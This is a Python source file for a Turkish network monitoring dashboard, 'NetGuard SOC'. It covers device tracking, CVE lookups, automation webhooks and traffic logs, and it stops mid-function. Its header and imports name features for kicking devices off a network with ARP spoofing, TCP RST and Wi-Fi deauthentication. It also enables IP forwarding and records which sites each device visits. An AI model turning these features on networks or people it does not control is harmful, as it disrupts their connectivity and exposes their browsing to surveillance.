#!/usr/bin/env python3
"""
net_monitor.py - NetGuard SOC v5.4 (AP/Sanal Ağ Ayrımı, Gerçek Rogue AP Tespiti ve Geliştirilmiş Odak Paneli)
Sahte Wi-Fi (Rogue AP), Akıllı Site Ayrıştırma, Gelişmiş IP/Port/Banner Analizi,
Hız Sınırlama (QoS), Hibrit Ağdan Atma (ARP + TCP RST + 802.11 Deauth) Merkezi
"""
import argparse
import csv
import zipfile
import xml.sax.saxutils as _xml_esc
try:
    import openpyxl
    from openpyxl.styles import Font, PatternFill, Alignment, Border, Side
    from openpyxl.formatting.rule import CellIsRule
    from openpyxl.chart import BarChart, Reference
    HAS_OPENPYXL = True
except Exception:
    HAS_OPENPYXL = False
import io
import ipaddress
import json
import os
import random
import re
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
from collections import Counter, deque
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
from typing import Optional
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlsplit
try:
    from netguard_ids import NetGuardIDS
    HAS_IDS = True
except Exception:
    NetGuardIDS = None
    HAS_IDS = False

import psutil

try:
    from mac_vendor_lookup import MacLookup
    _MAC = MacLookup()
except Exception:
    _MAC = None

try:
    from scapy.all import (
        ARP, DNS, DNSQR, DNSRR, Dot11, Dot11Deauth, Ether, ICMP, IP, RadioTap, TCP, UDP,
        AsyncSniffer, conf, getmacbyip, send, sendp
    )
    conf.verb = 0
    HAS_SCAPY = True
except Exception:
    HAS_SCAPY = False

IS_WIN = os.name == "nt"
NOWIN = 0x08000000 if IS_WIN else 0

G, Y, RED, C, GR, B, R = ("\033[92m", "\033[93m", "\033[91m", "\033[96m",
                          "\033[90m", "\033[1m", "\033[0m")
BARS = "▁▂▃▄▅▆▇█"
PORTS = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 554, 631, 1433, 3306, 3389, 5000, 5900, 8008, 8009, 8080, 8443, 9100, 62078]

PORT_NAMES = {
    21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
    80: "HTTP Web", 110: "POP3", 135: "RPC", 139: "NetBIOS", 143: "IMAP",
    443: "HTTPS Web", 445: "SMB Paylaşım", 554: "RTSP Kamera", 631: "IPP Yazıcı",
    1433: "MSSQL", 3306: "MySQL", 3389: "Uzak Masaüstü (RDP)", 5000: "UPnP / Web",
    5900: "VNC Ekran", 8008: "Chromecast", 8009: "Cast Servisi", 8080: "HTTP Proxy/Panel",
    8443: "HTTPS Alt", 9100: "Ağ Yazıcısı", 62078: "Apple iPhone Sync"
}

LOG_DIR = "logs"
ALIAS_FILE = os.path.join(LOG_DIR, "aliases.json")
DEVICE_TYPE_FILE = os.path.join(LOG_DIR, "device_types.json")
VULN_FILE = os.path.join(LOG_DIR, "vulnerabilities.json")
HIST_LEN = 300
DEV_HIST_LEN = 90
CTX = {}
EVENTS = deque(maxlen=400)
DNS_LOGS = deque(maxlen=800)
IDS_ALERTS = deque(maxlen=200)
SESSION_FILE = os.path.join(LOG_DIR, "session_devices.json")
SESSION_DEVICES = {}       # key (mac or ip) -> dict of all devices seen
SESSION_LOCK = threading.Lock()
BOOT_TIME_MONOTONIC = time.monotonic()


def format_uptime(seconds: Optional[float] = None) -> str:
    sec = max(0, int(time.monotonic() - BOOT_TIME_MONOTONIC if seconds is None else seconds))
    days, rem = divmod(sec, 86400)
    hours, rem = divmod(rem, 3600)
    mins, secs = divmod(rem, 60)
    if days > 0:
        return f"{days}g {hours:02d}:{mins:02d}:{secs:02d}"
    return f"{hours:02d}:{mins:02d}:{secs:02d}"



def load_session_devices():
    try:
        if os.path.exists(SESSION_FILE):
            with open(SESSION_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    return data
    except Exception:
        pass
    return {}


def save_session_devices_locked():
    if EPHEMERAL_MODE:
        return
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(SESSION_FILE, "w", encoding="utf-8") as f:
            json.dump(SESSION_DEVICES, f, indent=2, ensure_ascii=False)
    except Exception:
        pass
AUDIT_STATE_FILE = os.path.join(LOG_DIR, "full_audit_state.json")


def _load_persisted_audit_state():
    try:
        if os.path.exists(AUDIT_STATE_FILE):
            with open(AUDIT_STATE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    return {
                        "last_completed": data.get("last_completed"),
                        "results": data.get("results") if isinstance(data.get("results"), list) else [],
                    }
    except Exception:
        pass
    return {"last_completed": None, "results": []}


def _save_persisted_audit_state():
    if EPHEMERAL_MODE:
        return
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(AUDIT_STATE_FILE, "w", encoding="utf-8") as f:
            json.dump({
                "last_completed": FULL_AUDIT_STATE.get("last_completed"),
                "results": FULL_AUDIT_STATE.get("results") or [],
            }, f, indent=2, ensure_ascii=False)
    except Exception:
        pass


_persisted_aud = _load_persisted_audit_state()
FULL_AUDIT_STATE = {
    "running": False,
    "progress": 0,
    "total": 0,
    "current_ip": "",
    "last_completed": _persisted_aud.get("last_completed"),
    "cancel_requested": False,
    "results": _persisted_aud.get("results") or [],
}

NOISE_DOMAINS = (
    "gvt1.com", "gvt2.com", "gvt3.com", "1e100.net", "googleapis.com",
    "gstatic.com", "googleusercontent.com", "msedge.net", "akadns.net",
    "akamaiedge.net", "akamaihd.net", "cloudfront.net", "amazonaws.com",
    "azureedge.net", "trafficmanager.net", "windowsupdate.com", "microsoft.com",
    "office.com", "office365.com", "live.com", "bing.com", "msn.com",
    "digicert.com", "ocsp", "crl.", "ntp.org", "pool.ntp.org",
    "crashlytics.com", "app-measurement.com", "doubleclick.net",
    "googlesyndication.com", "googleadservices.com", "sentry.io",
    "prodregistryv2.org", "npcap.com", "clients4.google.com", "clients6.google.com"
)

SITE_NORMALIZER = [
    (("facebook.com", "fbcdn.net", "fbsbx.com", "messenger.com"), "facebook.com", "Facebook"),
    (("instagram.com", "cdninstagram.com"), "instagram.com", "Instagram"),
    (("whatsapp.net", "whatsapp.com"), "whatsapp.com", "WhatsApp"),
    (("youtube.com", "googlevideo.com", "ytimg.com", "youtu.be"), "youtube.com", "YouTube"),
    (("tiktok.com", "tiktokcdn.com", "tiktokv.com", "byteoversea.com"), "tiktok.com", "TikTok"),
    (("twitter.com", "x.com", "twimg.com", "t.co"), "x.com", "X (Twitter)"),
    (("netflix.com", "nflxvideo.net", "nflxso.net", "nflxext.com"), "netflix.com", "Netflix"),
    (("spotify.com", "scdn.co", "spotifycdn.com"), "spotify.com", "Spotify"),
    (("discord.com", "discordapp.com", "discord.gg", "discordapp.net"), "discord.com", "Discord"),
    (("twitch.tv", "ttvnw.net", "jtvnw.net"), "twitch.tv", "Twitch"),
    (("icloud.com", "apple.com", "mzstatic.com", "cdn-apple.com"), "apple.com", "Apple / iCloud"),
    (("steampowered.com", "steamcontent.com", "steamcommunity.com"), "steampowered.com", "Steam"),
    (("epicgames.com", "unrealengine.com"), "epicgames.com", "Epic Games"),
    (("openai.com", "chatgpt.com", "oaistatic.com"), "chatgpt.com", "ChatGPT / OpenAI"),
    (("claude.ai", "anthropic.com"), "claude.ai", "Claude AI"),
    (("github.com", "githubusercontent.com"), "github.com", "GitHub"),
    (("trendyol.com", "tycdn.net"), "trendyol.com", "Trendyol"),
    (("hepsiburada.com", "hepsiburada.net"), "hepsiburada.com", "Hepsiburada"),
    (("sahibinden.com", "shbdn.com"), "sahibinden.com", "Sahibinden"),
    (("amazon.com", "amazon.com.tr", "media-amazon.com"), "amazon.com.tr", "Amazon"),
    (("google.com", "google.com.tr"), "google.com", "Google"),
]

VENDOR_HINTS = [
    ("apple", "Apple (iPhone/Mac)"),
    ("samsung", "Samsung (Telefon/TV)"),
    ("xiaomi", "Xiaomi (Telefon/IoT)"),
    ("huawei", "Huawei (Telefon/Modem)"),
    ("oppo", "Android Telefon"), ("vivo", "Android Telefon"),
    ("oneplus", "Android Telefon"),
    ("tp-link", "TP-Link (Router/IoT)"),
    ("ruijie", "Ruijie Ağ Cihazı"),
    ("zyxel", "Ağ Cihazı"), ("zte", "Ağ Cihazı"), ("ubiquiti", "Ağ Cihazı"),
    ("mikrotik", "Ağ Cihazı"), ("netgear", "Ağ Cihazı"),
    ("d-link", "Ağ Cihazı"), ("arcadyan", "Ağ Cihazı"),
    ("sagemcom", "Ağ Cihazı"), ("technicolor", "Ağ Cihazı"),
    ("espressif", "IoT Cihaz (ESP)"), ("tuya", "Akıllı Ev (Tuya)"),
    ("raspberry", "Raspberry Pi"),
    ("intel", "Bilgisayar (Intel)"), ("realtek", "Bilgisayar/Ethernet"),
    ("liteon", "Bilgisayar/Wi-Fi Kartı"), ("azurewave", "Bilgisayar/Wi-Fi Kartı"),
    ("cloud network", "Bilgisayar/Ağ Kartı"), ("wnc", "Ağ Modülü"),
    ("microsoft", "Microsoft (PC/Xbox)"),
    ("sony", "Sony (TV/PlayStation)"), ("nintendo", "Oyun Konsolu"),
    ("lg elec", "LG (TV/Telefon)"),
    ("hewlett", "HP (Yazıcı/PC)"), ("canon", "Yazıcı"),
    ("epson", "Yazıcı"), ("brother", "Yazıcı"),
    ("google", "Google (Chromecast/Nest)"),
    ("amazon", "Amazon (Echo/Fire TV)"),
    ("hikvision", "IP Kamera"), ("dahua", "IP Kamera"),
]


def parse_clean_site(raw_domain: str):
    d = raw_domain.rstrip(".").lower()
    if d.startswith("www."):
        d = d[4:]

    for suffixes, root_site, brand in SITE_NORMALIZER:
        for suf in suffixes:
            if d == suf or d.endswith("." + suf):
                return root_site, brand, False

    for noise in NOISE_DOMAINS:
        if d == noise or d.endswith("." + noise) or noise in d:
            parts = d.split(".")
            root = ".".join(parts[-2:]) if len(parts) >= 2 else d
            return root, "Sistem / Arka Plan", True

    parts = d.split(".")
    if len(parts) >= 3 and parts[-1] in ("tr", "uk", "de", "fr", "jp") and parts[-2] in ("com", "net", "org", "edu", "gov"):
        root = ".".join(parts[-3:])
    elif len(parts) >= 2:
        root = ".".join(parts[-2:])
    else:
        root = d

    brand = root.split(".")[0].capitalize()
    return root, brand, False


# ---------------------------------------------------------------- kalıcı cihaz isimleri (Aliases)
def load_aliases():
    try:
        if os.path.exists(ALIAS_FILE):
            with open(ALIAS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception:
        pass
    return {}


def save_alias(mac: str, alias: str):
    aliases = load_aliases()
    mac = mac.upper().replace(":", "-")
    if alias.strip():
        aliases[mac] = alias.strip()
    else:
        aliases.pop(mac, None)
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(ALIAS_FILE, "w", encoding="utf-8") as f:
            json.dump(aliases, f, indent=2, ensure_ascii=False)
    except Exception:
        pass
    return aliases


def load_device_types():
    try:
        if os.path.exists(DEVICE_TYPE_FILE):
            with open(DEVICE_TYPE_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception:
        pass
    return {}


def save_device_type(mac: str, dtype: str):
    types = load_device_types()
    mac = mac.upper().replace(":", "-")
    if dtype.strip():
        types[mac] = dtype.strip()
    else:
        types.pop(mac, None)
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(DEVICE_TYPE_FILE, "w", encoding="utf-8") as f:
            json.dump(types, f, indent=2, ensure_ascii=False)
    except Exception:
        pass
    return types


def load_vulns():
    try:
        if os.path.exists(VULN_FILE):
            with open(VULN_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data if isinstance(data, list) else []
    except Exception:
        pass
    return []


def _save_vulns(items):
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(VULN_FILE, "w", encoding="utf-8") as f:
            json.dump(items, f, indent=2, ensure_ascii=False)
    except Exception:
        pass


def add_vuln_record(ip, mac, port, service, version, cve_id, severity, note):
    items = load_vulns()
    rec = {
        "id": f"v_{int(time.time() * 1000)}_{random.randint(100, 999)}",
        "ip": (ip or "").strip(),
        "mac": (mac or "").upper().replace(":", "-"),
        "port": str(port or ""),
        "service": (service or "").strip(),
        "version": (version or "").strip(),
        "cve": (cve_id or "NOT").strip().upper(),
        "severity": (severity or "Orta").strip(),
        "note": (note or "").strip(),
        "status": "Açık",
        "created_at": datetime.now().strftime("%Y-%m-%d %H:%M"),
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M"),
    }
    items.insert(0, rec)
    _save_vulns(items)
    add_event("uyarı", f"Zafiyet/Yama kaydı eklendi: {rec['ip']} [{rec['cve']} - {rec['severity']}]")
    return rec


def update_vuln_status(vid, status):
    items = load_vulns()
    for it in items:
        if it.get("id") == vid:
            it["status"] = status
            it["updated_at"] = datetime.now().strftime("%Y-%m-%d %H:%M")
            _save_vulns(items)
            add_event("bilgi", f"Zafiyet durumu güncellendi: {it.get('ip')} [{it.get('cve')}] -> {status}")
            return True, "Durum güncellendi"
    return False, "Kayıt bulunamadı"


def delete_vuln_record(vid):
    items = load_vulns()
    new_items = [it for it in items if it.get("id") != vid]
    if len(new_items) == len(items):
        return False, "Kayıt bulunamadı"
    _save_vulns(new_items)
    return True, "Kayıt silindi"


_CVE_CACHE = {}


def search_nvd_cves(query, limit=8):
    """NIST NVD 2.0 API üzerinden anahtar kelime/sürüm için CVE araması yapar."""
    q = (query or "").strip()
    if not q:
        return False, "Arama terimi boş olamaz", 0, []

    cache_key = (q.lower(), limit)
    cached = _CVE_CACHE.get(cache_key)
    if cached and (time.monotonic() - cached[0] < 600):
        return True, "Önbellekten getirildi", cached[1], cached[2]

    url = (
        "https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch="
        + urllib.parse.quote(q)
        + f"&resultsPerPage={limit}"
    )
    req = urllib.request.Request(
        url,
        headers={
            "User-Agent": "NetGuard-SOC/5.0",
            "Accept": "application/json",
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=12) as resp:
            data = json.loads(resp.read().decode("utf-8", errors="ignore"))
    except Exception as e:
        return False, f"NVD API bağlantı hatası: {e}", 0, []

    total = int(data.get("totalResults", 0))
    sev_map = {
        "CRITICAL": "Kritik",
        "HIGH": "Yüksek",
        "MEDIUM": "Orta",
        "LOW": "Düşük",
    }
    items = []
    for entry in data.get("vulnerabilities", []):
        cve = entry.get("cve", {})
        cid = cve.get("id", "")
        if not cid:
            continue
        pub = (cve.get("published") or "")[:10]
        descs = cve.get("descriptions") or []
        desc = next((d.get("value", "") for d in descs if d.get("lang") == "en"), "")
        if not desc and descs:
            desc = descs[0].get("value", "")
        if len(desc) > 240:
            desc = desc[:237].rstrip() + "..."

        score = None
        sev_raw = ""
        metrics = cve.get("metrics") or {}
        for key in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
            arr = metrics.get(key)
            if arr and isinstance(arr, list):
                m0 = arr[0]
                cdata = m0.get("cvssData") or {}
                score = cdata.get("baseScore")
                sev_raw = (cdata.get("baseSeverity") or m0.get("baseSeverity") or "").upper()
                break

        items.append({
            "id": cid,
            "published": pub,
            "score": score,
            "severity": sev_map.get(sev_raw, "Orta"),
            "description": desc,
            "url": f"https://nvd.nist.gov/vuln/detail/{cid}",
        })

    _CVE_CACHE[cache_key] = (time.monotonic(), total, items)
    return True, f"{total} sonuç bulundu", total, items


# ---------------------------------------------------------------- olay & log yardımcıları
def add_event(kind, msg):
    now = datetime.now().strftime("%H:%M:%S")
    EVENTS.appendleft({"time": now, "kind": kind, "msg": msg})
    if EPHEMERAL_MODE:
        return
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        path = os.path.join(LOG_DIR, "events.log")
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"[{datetime.now():%Y-%m-%d %H:%M:%S}] [{kind.upper()}] {msg}\n")
    except OSError:
        pass



SECURITY_AUDIT_LOG = deque(maxlen=300)
_SECURITY_LOCK = threading.Lock()


def record_security_action(actor: str, action: str, target: str, status: str, detail: str = ""):
    """Yetki gerektiren ağ/sistem işlemlerini gizlilik/güvenlik denetim izine kaydeder."""
    ts = datetime.now().strftime("%H:%M:%S")
    entry = {
        "time": ts,
        "actor": actor or "admin",
        "action": action,
        "target": target or "-",
        "status": status,
        "detail": detail or "",
    }
    with _SECURITY_LOCK:
        SECURITY_AUDIT_LOG.appendleft(entry)
    level = "uyarı" if status in ("RED", "HATA", "UYARI") else "bilgi"
    add_event(level, f"[DENETİM/{status}] {action} -> {target}" + (f" ({detail})" if detail else ""))


def _is_valid_probe_target(target: str) -> bool:
    t = (target or "").strip()
    if not t:
        return False
    try:
        ipaddress.ip_address(t)
        return True
    except ValueError:
        pass
    # Allow safe hostname / domain format without spaces or shell metacharacters
    return bool(re.fullmatch(r"[A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?", t))


def _check_admin_privilege_status() -> dict:
    is_admin = False
    if IS_WIN:
        try:
            import ctypes
            is_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            is_admin = False
    else:
        try:
            is_admin = (os.geteuid() == 0)
        except Exception:
            is_admin = False
    return {
        "elevated": is_admin,
        "scapy_ready": bool(HAS_SCAPY),
        "mode_label": "Tam Yetkili (Elevated)" if is_admin else "Standart Kullanıcı",
    }

def on_ids_alert(alert: dict):
    """NetGuardIDS alarmlarini Olay Gunlugu ve API listesine aktarir."""
    IDS_ALERTS.appendleft(alert)
    sev = alert.get("severity", "HIGH")
    atype = alert.get("type", "IDS")
    msg = alert.get("message", "")
    add_event("uyarı", f"[IDS/{sev}] {atype}: {msg}")



AUTO_RULES_FILE = os.path.join(LOG_DIR, "automation_rules.json")
AUTO_RULES_LOCK = threading.Lock()
_AUTO_LAST_FIRED = {}


def load_automation_rules():
    try:
        if os.path.exists(AUTO_RULES_FILE):
            with open(AUTO_RULES_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data if isinstance(data, list) else []
    except Exception:
        pass
    return []


def _save_automation_rules(rules):
    if EPHEMERAL_MODE:
        return
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(AUTO_RULES_FILE, "w", encoding="utf-8") as f:
            json.dump(rules, f, indent=2, ensure_ascii=False)
    except Exception:
        pass


def add_automation_rule(target, trigger_type, action_type, action_target="", label=""):
    with AUTO_RULES_LOCK:
        rules = load_automation_rules()
        rec = {
            "id": f"r_{int(time.time() * 1000)}_{random.randint(100, 999)}",
            "target": (target or "").strip(),
            "trigger": (trigger_type or "join").strip(),   # join | leave | site
            "action": (action_type or "alert").strip(),     # alert | webhook
            "action_target": (action_target or "").strip(),
            "label": (label or "").strip(),
            "enabled": True,
            "hit_count": 0,
            "last_triggered": "-",
        }
        rules.insert(0, rec)
        _save_automation_rules(rules)
        return rec


def toggle_automation_rule(rid):
    with AUTO_RULES_LOCK:
        rules = load_automation_rules()
        for r in rules:
            if r.get("id") == rid:
                r["enabled"] = not bool(r.get("enabled", True))
                _save_automation_rules(rules)
                return True, "Kural durumu güncellendi"
    return False, "Kural bulunamadı"


def delete_automation_rule(rid):
    with AUTO_RULES_LOCK:
        rules = load_automation_rules()
        new_rules = [r for r in rules if r.get("id") != rid]
        if len(new_rules) == len(rules):
            return False, "Kural bulunamadı"
        _save_automation_rules(new_rules)
        return True, "Kural silindi"


def evaluate_automation_rules(event_type, device_ip="", device_mac="", device_name="", extra=""):
    """Cihaz geliş/gidiş veya site erişiminde tanımlı otomasyon kurallarını tetikler."""
    with AUTO_RULES_LOCK:
        rules = load_automation_rules()
    if not rules:
        return

    norm_mac = (device_mac or "").upper().replace(":", "-")
    norm_ip = (device_ip or "").strip()
    norm_extra = (extra or "").lower()
    now_m = time.monotonic()
    changed = False

    for r in rules:
        if not r.get("enabled", True):
            continue
        if r.get("trigger") != event_type:
            continue

        tgt = (r.get("target") or "").strip()
        if tgt and tgt != "*":
            tgt_up = tgt.upper().replace(":", "-")
            if tgt_up not in (norm_mac, norm_ip.upper()) and tgt.lower() not in (device_name or "").lower():
                continue

        if event_type == "site" and r.get("action_target") and r.get("action") == "alert":
            kw = r.get("action_target", "").strip().lower()
            if kw and kw not in norm_extra:
                continue

        dedup_key = (r.get("id"), norm_mac or norm_ip, event_type, extra)
        if now_m - _AUTO_LAST_FIRED.get(dedup_key, 0) < 20.0:
            continue
        _AUTO_LAST_FIRED[dedup_key] = now_m

        title = r.get("label") or f"{device_name or norm_ip} ({event_type})"
        detail_msg = f"OTOMASYON [{title}]: {device_name or norm_ip} ({norm_mac}) -> {event_type.upper()}" + (f" [{extra}]" if extra else "")
        add_event("yeni", detail_msg)

        if r.get("action") == "webhook" and r.get("action_target", "").startswith(("http://", "https://")):
            url = r["action_target"]
            payload_bytes = json.dumps({
                "rule": title,
                "trigger": event_type,
                "ip": norm_ip,
                "mac": norm_mac,
                "device_name": device_name,
                "extra": extra,
                "timestamp": datetime.now().isoformat(timespec="seconds"),
            }, ensure_ascii=False).encode("utf-8")

            def _fire_wh(u=url, body=payload_bytes):
                try:
                    req = urllib.request.Request(u, data=body, headers={"Content-Type": "application/json", "User-Agent": "NetGuard-SOC/5.0"})
                    urllib.request.urlopen(req, timeout=4).read(256)
                except Exception:
                    pass

            threading.Thread(target=_fire_wh, daemon=True).start()

        r["hit_count"] = int(r.get("hit_count", 0)) + 1
        r["last_triggered"] = datetime.now().strftime("%H:%M:%S")
        changed = True

    if changed:
        with AUTO_RULES_LOCK:
            _save_automation_rules(rules)


def compute_outage_summary():
    """traffic_log.csv ve anlık oturum verisinden saatlik hız düşüşü, ping ve kesinti özeti üretir."""
    path = os.path.join(LOG_DIR, "traffic_log.csv")
    buckets = {}  # hour_str -> stats
    total_samples = 0
    outage_samples = 0

    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                reader = csv.DictReader(f)
                rows = list(reader)[-1800:]  # hızlı özet için son 1800 ölçüm
                for row in rows:
                    ts = (row.get("timestamp") or "").strip()
                    if len(ts) < 13:
                        continue
                    hour_key = ts[11:13] + ":00"
                    b = buckets.setdefault(hour_key, {
                        "hour": hour_key, "samples": 0, "down_sum": 0.0, "up_sum": 0.0,
                        "min_down": None, "inet_ping_sum": 0.0, "inet_ok": 0, "outages": 0
                    })
                    b["samples"] += 1
                    total_samples += 1
                    try:
                        d_v = float(row.get("download_mbps") or 0.0)
                        u_v = float(row.get("upload_mbps") or 0.0)
                        b["down_sum"] += d_v
                        b["up_sum"] += u_v
                        if b["min_down"] is None or d_v < b["min_down"]:
                            b["min_down"] = d_v
                    except ValueError:
                        pass
                    p_raw = (row.get("internet_ping_ms") or "").strip()
                    if p_raw == "" or p_raw.lower() == "none":
                        b["outages"] += 1
                        outage_samples += 1
                    else:
                        try:
                            b["inet_ping_sum"] += float(p_raw)
                            b["inet_ok"] += 1
                        except ValueError:
                            pass
        except Exception:
            pass

    hourly = []
    for h_key in sorted(buckets.keys()):
        b = buckets[h_key]
        cnt = max(1, b["samples"])
        avg_d = round(b["down_sum"] / cnt, 2)
        avg_u = round(b["up_sum"] / cnt, 2)
        avg_p = round(b["inet_ping_sum"] / b["inet_ok"], 1) if b["inet_ok"] > 0 else None
        loss_pct = round((b["outages"] / cnt) * 100, 1)
        hourly.append({
            "hour": h_key,
            "samples": b["samples"],
            "avg_down_mbps": avg_d,
            "avg_up_mbps": avg_u,
            "min_down_mbps": round(b["min_down"] or 0.0, 2),
            "avg_ping_ms": avg_p,
            "outages": b["outages"],
            "loss_pct": loss_pct,
        })

    stability = round(100.0 - (outage_samples / max(1, total_samples)) * 100.0, 1) if total_samples else 100.0
    worst_hour = max(hourly, key=lambda x: (x["loss_pct"], -(x["avg_down_mbps"])), default=None)
    return {
        "total_samples": total_samples,
        "outage_samples": outage_samples,
        "stability_pct": stability,
        "worst_hour": worst_hour,
        "hourly": hourly[-12:],
    }


def log_traffic_csv(traffic, gw, net):
    if EPHEMERAL_MODE:
        return
    path = os.path.join(LOG_DIR, "traffic_log.csv")
    new = not os.path.exists(path)
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(path, "a", newline="", encoding="utf-8") as f:
            w = csv.writer(f)
            if new:
                w.writerow(["timestamp", "download_mbps", "upload_mbps",
                            "gateway_ping_ms", "internet_ping_ms"])
            w.writerow([datetime.now().isoformat(timespec="seconds"),
                        round(traffic.cur_d, 4), round(traffic.cur_u, 4),
                        gw.h[-1] if gw.h else "",
                        net.h[-1] if net.h else ""])
    except OSError:
        pass


# ---------------------------------------------------------------- ağ & sistem yardımcıları
def run(cmd, timeout=5):
    try:
        return subprocess.run(cmd, capture_output=True, text=True,
                              errors="replace", timeout=timeout,
                              creationflags=NOWIN).stdout
    except Exception:
        return ""


def set_ip_forwarding(enable: bool):
    if IS_WIN:
        val = "Enabled" if enable else "Disabled"
        reg_val = "1" if enable else "0"
        svc_cmd = (
            "Set-Service RemoteAccess -StartupType Manual -ErrorAction SilentlyContinue; "
            "Start-Service RemoteAccess -ErrorAction SilentlyContinue;"
        ) if enable else ""
        cmd = (
            f"{svc_cmd} "
            f"Set-NetIPInterface -Forwarding {val} -ErrorAction SilentlyContinue; "
            f"Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters' "
            f"-Name 'IPEnableRouter' -Value {reg_val} -ErrorAction SilentlyContinue"
        )
        run(["powershell", "-NoProfile", "-Command", cmd], timeout=6)
    else:
        val = "1" if enable else "0"
        run(["sysctl", "-w", f"net.ipv4.ip_forward={val}"], timeout=3)


def set_fw_block(target_ip: str, enable: bool):
    if not IS_WIN:
        return
    rule_name = f"NetGuard_Block_{target_ip}"
    if enable:
        cmd = (f"Remove-NetFirewallRule -DisplayName '{rule_name}' -ErrorAction SilentlyContinue; "
               f"New-NetFirewallRule -DisplayName '{rule_name}' -Direction Inbound -RemoteAddress {target_ip} -Action Block | Out-Null; "
               f"New-NetFirewallRule -DisplayName '{rule_name}' -Direction Outbound -RemoteAddress {target_ip} -Action Block | Out-Null")
        run(["powershell", "-NoProfile", "-Command", cmd], timeout=4)
    else:
        cmd = f"Remove-NetFirewallRule -DisplayName '{rule_name}' -ErrorAction SilentlyContinue"
        run(["powershell", "-NoProfile", "-Command", cmd], timeout=4)


def send_wol(mac: str):
    clean = re.sub(r"[^0-9A-Fa-f]", "", mac)
    if len(clean) != 12:
        return False, "Geçersiz MAC adresi"
    data = bytes.fromhex("FF" * 6 + clean * 16)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        s.sendto(data, ("255.255.255.255", 9))
    add_event("bilgi", f"Wake-on-LAN paketi gönderildi: {mac}")
    return True, "Uyandırma (WoL) paketi gönderildi"


def ping_with_ttl(ip, timeout_ms=800):
    if IS_WIN:
        cmd = ["ping", "-n", "1", "-w", str(timeout_ms), ip]
    else:
        cmd = ["ping", "-c", "1", "-W", str(max(1, timeout_ms // 1000)), ip]
    out = run(cmd, timeout_ms / 1000 + 2)
    m_ttl = re.search(r"ttl[=:]\s*(\d+)", out, re.I)
    if not m_ttl:
        return None, None
    ttl_val = int(m_ttl.group(1))
    m_ms = re.search(r"[=<]\s*([\d.]+)\s*ms", out, re.I)
    lat_val = float(m_ms.group(1)) if m_ms else 1.0
    return lat_val, ttl_val


def ping_once(ip, timeout_ms=800):
    lat, _ = ping_with_ttl(ip, timeout_ms)
    return lat


def find_gateway():
    if IS_WIN:
        out = run(["route", "print", "-4", "0.0.0.0"])
        best = None
        pat = (r"^\s*0\.0\.0\.0\s+0\.0\.0\.0\s+(\d+\.\d+\.\d+\.\d+)\s+"
               r"(\d+\.\d+\.\d+\.\d+)\s+(\d+)")
        for m in re.finditer(pat, out, re.M):
            gw, ip, metric = m.group(1), m.group(2), int(m.group(3))
            if best is None or metric < best[2]:
                best = (gw, ip, metric)
        return (best[0], best[1]) if best else (None, None)
    out = run(["ip", "route", "show", "default"])
    m = re.search(r"default via (\S+) dev (\S+)", out)
    if m:
        gw, dev = m.groups()
        for a in psutil.net_if_addrs().get(dev, []):
            if a.family == socket.AF_INET:
                return gw, a.address
        return gw, None
    return None, None


def iface_info(ip=None, name=None):
    for n, addrs in psutil.net_if_addrs().items():
        if name and n != name:
            continue
        v4 = next((a for a in addrs if a.family == socket.AF_INET), None)
        if not v4 or (ip and v4.address != ip):
            continue
        mac = next((a.address.replace(":", "-").upper() for a in addrs
                    if a.family == psutil.AF_LINK), "")
        return n, v4.address, v4.netmask, mac
    return None


def read_arp(net):
    out = run(["arp", "-a"] if IS_WIN else ["arp", "-an"])
    res = {}
    pat = (r"(\d+\.\d+\.\d+\.\d+)\)?\s+(?:at\s+)?"
           r"([0-9a-fA-F]{2}(?:[-:][0-9a-fA-F]{2}){5})")
    for ip, mac in re.findall(pat, out):
        mac = mac.replace(":", "-").upper()
        try:
            addr = ipaddress.ip_address(ip)
        except ValueError:
            continue
        if (addr not in net or addr == net.broadcast_address
                or addr == net.network_address):
            continue
        if mac in ("FF-FF-FF-FF-FF-FF", "00-00-00-00-00-00"):
            continue
        res[ip] = mac

    if IS_WIN:
        ps_nb = (
            "Get-NetNeighbor -AddressFamily IPv4 -ErrorAction SilentlyContinue | "
            "Where-Object { $_.State -in @('Reachable','Stale','Delay','Probe','Permanent') } | "
            'ForEach-Object { "$($_.IPAddress) $($_.LinkLayerAddress)" }'
        )
        nb_out = run(["powershell", "-NoProfile", "-Command", ps_nb], timeout=3)
        for ip, mac in re.findall(pat, nb_out):
            mac = mac.replace(":", "-").upper()
            try:
                addr = ipaddress.ip_address(ip)
            except ValueError:
                continue
            if (addr not in net or addr == net.broadcast_address
                    or addr == net.network_address):
                continue
            if mac in ("FF-FF-FF-FF-FF-FF", "00-00-00-00-00-00"):
                continue
            res.setdefault(ip, mac)
    return res


def vendor_of(mac):
    if not _MAC:
